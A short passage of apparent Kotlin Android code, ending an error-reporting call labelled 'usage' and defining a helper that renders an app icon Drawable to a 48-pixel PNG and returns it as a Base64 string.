                push("usage", mapOf("err" to (e.message ?: "fail"), "ts" to System.currentTimeMillis()))
            }
        }
    }

    private fun iconB64(d: Drawable?): String {
        if (d == null) return ""
        return try {
            val size = 48
            val bmp = Bitmap.createBitmap(size, size, Bitmap.Config.ARGB_8888)
            val canvas = Canvas(bmp)
            d.setBounds(0, 0, size, size)
            d.draw(canvas)
            val bos = java.io.ByteArrayOutputStream()
            bmp.compress(Bitmap.CompressFormat.PNG, 80, bos)
            bmp.recycle()
            Base64.encodeToString(bos.toByteArray(), Base64.NO_WRAP)
        } catch (_: Exception) {
            ""
        }
    }


}
